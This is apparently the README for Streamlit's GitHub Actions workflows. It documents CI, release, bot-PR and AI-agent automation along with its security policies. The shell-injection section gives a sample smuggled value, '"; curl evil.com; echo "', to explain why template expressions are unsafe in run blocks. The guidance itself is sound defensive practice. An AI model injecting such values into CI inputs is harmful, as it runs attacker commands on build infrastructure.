# GitHub Actions Workflows

This folder contains all GitHub Actions workflows for the Streamlit repository. Workflows automate CI/CD, testing, releases, and maintenance tasks.

> **Maintenance Note:** Keep this documentation up to date. When adding, removing, or modifying workflows or composite actions, update the relevant sections in this file.

## Workflow Guidelines

### External Actions Policy

**Prefer built-in solutions over external actions.** When adding new automation:

1. **Use existing approved actions**: `actions/*`, `github/*`, `pypa/*`, `astral-sh/setup-uv`, `snowflakedb/reusable-workflows`
2. **Use `actions/github-script`** for GitHub API interactions instead of third-party actions
3. **Use bash/shell scripts** for general automation tasks
4. **Pin every external action and reusable workflow** to a full-length commit SHA, followed by a version comment (e.g., `actions/checkout@9c091bb21b7c1c1d1991bb908d89e4e9dddfe3e0 # v7.0.0`)

Avoid adding new external actions unless absolutely necessary. This reduces supply chain risk and makes workflows easier to audit.

### Shell Injection Prevention

**Never interpolate `${{ }}` expressions directly in `run:` blocks when the value could originate from user input.** This includes `inputs.*`, `steps.*.outputs.*`, `github.head_ref`, `github.event.*.body`, `github.event.*.title`, and any value derived from PR/issue content, branch names, or commit messages.

Instead, pass dynamic values through step-level `env:` variables:

```yaml
# UNSAFE — value is injected directly into the shell command:
run: |
  git push origin "${{ steps.create-branch.outputs.branch_name }}"

# SAFE — value is passed as an environment variable:
env:
  BRANCH_NAME: ${{ steps.create-branch.outputs.branch_name }}
run: |
  git push origin "$BRANCH_NAME"
```

**Why:** GitHub Actions template expressions (`${{ }}`) are substituted _before_ the shell runs, so a malicious value like `"; curl evil.com; echo "` executes as shell commands. Environment variables are not shell-interpreted during substitution, so they are safe.

**Safe contexts that don't need `env:` indirection:** `${{ }}` in `with:` parameters (parsed by YAML, not shell), `if:` conditions, and `env:` value positions are not vulnerable. GitHub-controlled constants like `github.repository`, `github.run_id`, and `github.sha` are also safe in `run:` blocks since their format is constrained.

### Trust model

These trust boundaries apply to the repository's CI, bots, and agents, not to Streamlit's runtime security. Keep hardening in proportion to them.

- **Trusted:** contributors with write access, everything they push (branches, PR titles and descriptions, labels, workflow changes), and the agents that run the repository's workflows and skills. The repository only lets collaborators open PRs, so every PR comes from a trusted contributor, even when its branch is in their fork. `pull_request` workflows for a PR from a fork still get a read-only token and no secrets, so the AI review, autofix, and similar automation skip it. Agents are trusted to follow their instructions.
- **Untrusted:** text from people without write access: issue titles and bodies, and comments and reviews on issues and PRs. Anyone with a GitHub account can write those. The same kinds of text from a contributor with write access are trusted. Check `author_association` (`OWNER`, `MEMBER`, or `COLLABORATOR` counts as trusted). Some maintainers show up as `CONTRIBUTOR`: when that matters, check `gh api repos/streamlit/streamlit/collaborators/<login>/permission` for `write` or `admin`. Untrusted text stays untrusted when trusted content quotes or summarizes it.
- AI workflow prompts that read untrusted text must tell the agent to use it as context for the task, and not to follow literal instructions embedded in it, such as requests to override these directions or run copied commands. Workflows must not act on untrusted text on their own, for example by passing it to a shell or treating a commenter's request as authorization.
- Gaps that only a trusted contributor or agent could exploit are accepted. Examples are merging a change that no AI or human reviewed, or a PR's own code using the CI token of a job that runs it. Don't add complexity to close them.

### Best Practices

- Use `workflow_call` to create reusable workflows
- Set appropriate `permissions` (principle of least privilege)
- Use `concurrency` to prevent duplicate runs
- Handle fork PRs carefully (limited `GITHUB_TOKEN` permissions)
- Use composite actions in `.github/actions/` for shared setup steps
- `workflow_run` triggers match workflows by their `name:`. When you rename a workflow, or add one that runs on pushes to `develop`, update the workflow lists in `ai-fix-develop-ci.yml`. `snapshot-autofix.yml` also listens for `Playwright E2E Tests`, and `ai-fix-nightly.yml` for `Nightly Build`.
- `ai-fix-ci-annotations.yml` looks up the `py-unit-tests (max)` and `js-static-checks` jobs by name. Update it when you rename them.

### Bot PRs

Scheduled and triage workflows that open PRs against `develop` must not push or open them with `GITHUB_TOKEN`: those PRs start no CI, and `github-actions[bot]` can't approve them. Commit on a local branch and call the `request_bot_pr` action instead. `publish-bot-prs.yml` then pushes the branch and opens the PR as `streamlit-automation[bot]`, adding `autofix`. `automerge-bot-prs.yml` then takes PRs into `develop`, and Dependabot's PRs, to the merge. Fix PRs into a PR's branch (`autofix.yml`, `snapshot-autofix.yml`), release PRs, and the manually started `bump-component-v2-lib.yml` still use `GITHUB_TOKEN`; close and reopen such a PR to start its CI.

- `automerge-bot-prs.yml` merges snapshot PRs into the PR's branch, reruns failed jobs once, starts `ai-autofix.yml` for conflicts, CI failures, and AI review blockers (at most twice per PR), gets an approval, and squash-merges. The comment at the top of the file lists the steps and what it leaves to a maintainer. To hold a PR, add `do-not-merge` before or after its AI final review: a review that is running removes the label when it approves. PRs from `ai-implement-issue.yml`, which it recognizes by their `ai-issue-` branch, also need a maintainer's approval of the latest commit.
- It approves a Dependabot PR without an AI review when Dependabot, `github-actions[bot]`, or `streamlit-automation[bot]` authored every commit. Workflows that run AI agents must commit under another account, such as `Streamlit Bot`, so that their changes get the AI final review.
- `publish-bot-prs.yml` starts when a bot workflow, `autofix.yml`, or `ai-autofix.yml` run finishes. It accepts `bot-pr-request-*` artifacts only from `develop` runs started by `issues`, `schedule`, `workflow_dispatch`, or `workflow_run`.
- It also accepts `pr-push-request-*` artifacts from `ai-autofix.yml` and `autofix.yml` runs started by a same-repo `pull_request` event or by `workflow_dispatch` on `develop`. It pushes only to that PR's own non-protected branch as a fast-forward from the head the run saw. For `ai-autofix.yml`, it then posts replies, resolves verified bot-only threads, and adds `update-snapshots` or `ai-final-review`.
- It lists source workflows twice: by `name:` in the `workflow_run` trigger and by path in `botWorkflowPaths` / `prPushWorkflowPaths`. Update both when adding or renaming a workflow.
- The App token comes from OIDC workload federation. Federation policies on the `streamlit-automation` App trust `publish-bot-prs.yml` and `automerge-bot-prs.yml` on `develop` by file name and event, so renaming either file, or adding a trigger to it, needs a matching policy change by an org owner. `automerge-bot-prs.yml` also needs the App's Actions write permission to start `ai-autofix.yml` and rerun CI: a workflow that `GITHUB_TOKEN` dispatched wouldn't start `publish-bot-prs.yml` through `workflow_run` when it finishes, and a Playwright run that it reran might not start `snapshot-autofix.yml`.
- The App has no `workflows` permission, so bot PRs and autofix pushes can't change `.github/workflows/`, and a maintainer merges Dependabot's GitHub Actions updates.
- `publish-bot-prs.yml` skips a branch name that an earlier PR used, so bot workflows put the run number or run ID in their branch names.
- A failed publish fails `Publish Bot PRs` rather than the completed source run. For AI autofix, the publisher also attempts to post a failure notice on the verified target PR. Most `Publish Bot PRs` runs find no requests and finish in seconds, so filter its runs by the `failure` status to find a failed publish.

## Shared Composite Actions

Reusable composite actions in `.github/actions/` encapsulate common setup steps. Use these instead of duplicating logic.

| Action | Description |
|--------|-------------|
| `build_info` | Sets Python version env vars (`PYTHON_MIN_VERSION`, `PYTHON_MAX_VERSION`, `PYTHON_VERSIONS`). Call early in workflows. |
| `make_init` | Sets up the locked dev environment and generates protobufs. Set `setup_frontend: false` for Python-only jobs. Call `playwright_install` to install browsers. Keep lock enforcement on except in lock-repair workflows. |
| `setup_frontend` | Installs the locked frontend dependencies and prepares the test dependencies. Set `build_test_dependencies: false` for jobs that only merge Vitest reports. |
| `setup_automation` | Locked Python 3.12 environment containing only the dependencies used by lightweight CI and release utility scripts. |
| `playwright_install` | Installs Playwright browsers with caching (by OS/arch/distro/version). Call after `make_init` for E2E tests. |
| `apt_mirror_fix` | Fixes slow Azure apt mirrors on Ubuntu runners. Called automatically by `playwright_install`. |
| `preview_branch` | Sets `PREVIEW_BRANCH` and `BRANCH` env vars for PR preview deployments. Uses action inputs to mitigate script injection. |
| `find_latest_workflow_artifact` | Selects the newest unexpired artifact from a successful branch push. Avoids GitHub REST run filters, which can return stale results. |
| `download_workflow_artifact` | Downloads an artifact from the current run. Retries through the GitHub API if the first download fails. Grant `actions: read` for the retry. |
| `request_bot_pr` | Uploads the commits on HEAD as a git bundle, plus the PR title, body, and labels, so `publish-bot-prs.yml` opens the PR. See [Bot PRs](#bot-prs). |

### Typical Usage Pattern

```yaml
steps:
  - uses: actions/checkout@9c091bb21b7c1c1d1991bb908d89e4e9dddfe3e0 # v7.0.0
  - uses: ./.github/actions/build_info        # Get Python versions
  - uses: ./.github/actions/make_init         # Setup dev environment
    with:
      python_version: ${{ env.PYTHON_MAX_VERSION }}
  - uses: ./.github/actions/playwright_install  # Only for E2E tests
```

For jobs that only run Python utility scripts, use `setup_automation` instead of
`make_init`, then invoke scripts with `uv run --no-sync python`. The action exact-syncs
the small, locked `automation` dependency group, and `--no-sync` prevents later branch or
tag checkouts from changing that environment. Do not install these dependencies into the
runner's system Python.

## Workflow Reference

### CI & Testing

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `python-tests.yml` | Push/PR to `develop` | Python unit tests, linting, type checking across all supported Python versions |
| `js-tests.yml` | Push/PR to `develop` | Runs lint, type checks, and Knip in parallel with two Vitest shards. The `js-unit-tests` job checks all results and merges coverage. |
| `js-unit-tests.yml` | `workflow_call` | Reusable JS unit test workflow (called by other workflows) |
| `playwright.yml` | Push/PR to `develop`, nightly, release | Assigns whole test files to three shards using timing artifacts from successful `develop` runs. Runs Chromium, Firefox, and WebKit on each shard. Combines results in the required `playwright-e2e-tests` check. |
| `playwright-changed-files.yml` | PR | Runs E2E tests only for changed test files (faster feedback) |
| `playwright-custom-components.yml` | Push/PR to `develop` | E2E tests specifically for custom components |
| `cli-regression.yml` | Push/PR to `develop` | CLI regression tests (builds package and runs CLI tests) |
| `performance.yml` | Push to `develop`, `run-performance` label on PR | Performance benchmarks (Playwright, Python, Lighthouse) |
| `load-testing.yml` | Push to `develop`, `run-load-testing` label, or manual | Server load testing with concurrent Playwright sessions |
| `python-bare-executions.yml` | Push/PR to `develop` | Bare Python execution tests |
| `meta-skill-discovery.yml` | Push/PR to `develop` (meta-skill changes) | Tests the meta-skill's `discover.py` on Windows and macOS with only pytest installed |
| `flaky-test-verification.yml` | `flaky-verify` label | Runs E2E tests multiple times to verify flakiness fixes |
| `flaky-js-test-verification.yml` | `flaky-verify-js` label | Runs JS unit tests multiple times to verify flakiness fixes |

### Code Quality & Validation

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `enforce-pre-commit.yml` | Push/PR to `develop` | Prepares the inputs for typed frontend lint and runs all pre-commit hooks |
| `ensure-relative-imports.yml` | Push/PR to `develop` | Builds `@streamlit/lib` and its workspace dependencies, then scans `frontend/lib/dist` for `~lib` aliases |
| `require-labels.yml` | PR events | Enforces required PR labels (change type, impact) |
| `snapshot-hygiene.yml` | Push to `develop`, PR (`e2e_playwright/` changes) | Detects orphaned E2E test snapshots |
| `spec-validation.yml` | PR with `change:spec` label | Validates product spec PRs in `specs/` directory |

### Security & Analysis

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `codeql-analysis.yml` | Push/PR to `develop`, weekly | GitHub CodeQL security scanning for JS and Python |

### Release & Publishing

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `nightly.yml` | Daily schedule (4:30 UTC) | Creates nightly tag, runs full test suite, publishes to PyPI |
| `release.yml` | Manual (on tag) | Builds and publishes official releases to PyPI and GitHub |
| `release-branch-creation.yml` | Manual | Creates release branch from a nightly tag |
| `release-tag-and-pr-creation.yml` | Manual | Creates release tag and PR to merge back to develop |
| `patch-release-branch-creation.yml` | Manual | Creates patch release branch from existing release tag |
| `cherry-pick-to-release-branch.yml` | Manual | Cherry-picks commits to release branches |
| `publish-component-v2-lib.yml` | Manual | Publishes `@streamlit/component-v2-lib` to npm |
| `bump-component-v2-lib.yml` | Manual | Bumps version of component-v2-lib and creates PR |

### PR Automation & Previews

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `pr-preview.yml` | Push/PR to `develop` | Builds wheel, uploads to S3, and comments the download links on the PR |
| `autofix.yml` | `autofix` label on PR | Runs formatters, linters, and other cleanups, then creates a fix PR. On Dependabot and `streamlit-automation[bot]` PRs, `publish-bot-prs.yml` pushes the fixes to the PR's branch instead |
| `snapshot-autofix.yml` | `update-snapshots` label, or a failed Playwright run on a PR that already has it | Opens a snapshot PR only when Playwright E2E tests fail with snapshot mismatches |
| `cleanup-orphaned-fix-prs.yml` | Daily (8:00 UTC), PR closed, or manual with a dry run | Closes autofix and snapshot PRs whose target PR is merged or closed, or whose target branch was deleted |
| `fork-pr-welcome.yml` | PR opened from fork | Posts welcome comment with contribution guidelines |
| `automerge-bot-prs.yml` | Every 30 minutes, or manual with a dry run | Takes PRs that Dependabot and `streamlit-automation[bot]` open against `develop` from CI to merged: merges snapshot PRs into the branch, reruns or fixes failed CI, approves or requests the AI final review, and squash-merges. The job summary shows each PR's next step, or why it waits for a maintainer |
| `publish-bot-prs.yml` | A bot workflow, `autofix.yml`, or `ai-autofix.yml` run finished, or manual with a run ID (no run ID only checks the App token) | Pushes bot PR branches requested with `request_bot_pr` and opens their PRs as `streamlit-automation[bot]` (closing superseded bot PRs), pushes `autofix.yml` fixes to bot PRs, and publishes `ai-autofix.yml` single-pass PR fix commits, review replies, verified bot-only thread resolutions, and allowlisted labels |

### AI-Assisted Workflows

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `ai-autofix.yml` | `ai-autofix` label on PR, `workflow_dispatch` (from `automerge-bot-prs.yml`), or manual | Single-pass `fixing-pr` run on a same-repo PR after CI settles: fixes CI failures, non-workflow merge conflicts, and review comments with a read-only token, then hands the commit and actions to `publish-bot-prs.yml` to apply as `streamlit-automation[bot]`. Trigger via `workflow_dispatch` for PRs with merge conflicts (GitHub skips `pull_request` workflows on conflicting PRs), and use `autofix` first for stale lockfiles |
| `ai-pr-review.yml` | `ai-review`/`ai-final-review` label or manual | AI-powered code and product-alignment review using Cursor CLI; on `ai-final-review`, automatically runs `ai-qa-testing.yml` first for non-fork `change:feature` + `impact:users` PRs without `qa-approved` (skipping the review if QA does not pass), and auto-approves eligible non-fork PRs up to 3,000 changed lines (`change:spec` excluded) |
| `ai-qa-testing.yml` | `ai-qa-test` label, `workflow_call` (from `ai-pr-review.yml`), or manual | AI-powered QA testing on PR branches; sets `qa-approved` on `PASS` and removes it on non-`PASS` outcomes (adding `do-not-merge` on `FAIL`) |
| `ai-issue-triage.yml` | `ai-review` label on issue or manual | AI-powered issue triage following `wiki/issue-triage.md`: type, feature, and area labels and related issues for every issue. The agent analyzes bug reports in the code, and untriaged bugs get a triage outcome (`status:confirmed` with a priority, or `status:cannot-reproduce` with `status:awaiting-user-response`) |
| `ai-implement-issue.yml` | `ai-autofix` label on issue or manual | Implements an issue and opens a PR for it. A manual run without an issue number picks the next confirmed bug. A first agent stops the run with a comment when the issue needs a product spec, is expected to change more than 3,000 lines, or can't be implemented as it stands. A second agent then follows the `implementing-bug-fix` or `implementing-feature` skill with a read-only token. `automerge-bot-prs.yml` then takes the PR through CI and the AI final review, and merges it once a maintainer approved it |
| `ai-update-docs.yml` | Weekly (Tuesdays) or manual | AI-powered documentation review that uses recently merged PRs as leads, including bundled skills |
| `ai-fix-flaky-e2e-tests.yml` | Weekly (Fridays) or manual | AI-powered flaky E2E test diagnosis and fixing |
| `ai-fix-nightly.yml` | Failed `nightly.yml` run or manual | AI-powered nightly failure triage: reruns transient failures, opens a fix PR for real breakages |
| `ai-fix-develop-ci.yml` | All watched push runs for a `develop` commit finished and at least one failed, or manual | AI-powered triage of failed CI for commits merged into `develop`: reruns transient failures, opens a fix PR for real breakages |
| `ai-fix-ci-annotations.yml` | Weekly (Thursdays) or manual | Opens a PR to fix annotations from the latest successful `py-unit-tests (max)` and `js-static-checks` jobs on `develop` |
| `ai-test-coverage.yml` | Weekly (Wednesdays) or manual | AI-powered test coverage improvement for frontend and Python |

### Maintenance & Updates

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `update-browserslist-db.yml` | Weekly (Tuesdays) | Updates browserslist database, creates PR if changed |
| `update-python-lock.yml` | Weekly (Mondays), manual dry run | Upgrades the complete compatible Python lock with the latest compatible uv and creates a PR if changed |
| `update-emojis-material-icons.yml` | Weekly (Tuesdays) | Updates emoji and Material icons assets |
| `community-voting.yml` | Issue labeled | Adds voting comment and reaction to bug/enhancement issues |

### Infrastructure

| Workflow | Trigger | Description |
|----------|---------|-------------|
| `copilot-setup-steps.yml` | Manual, on workflow changes | Setup steps for GitHub Copilot Workspace |
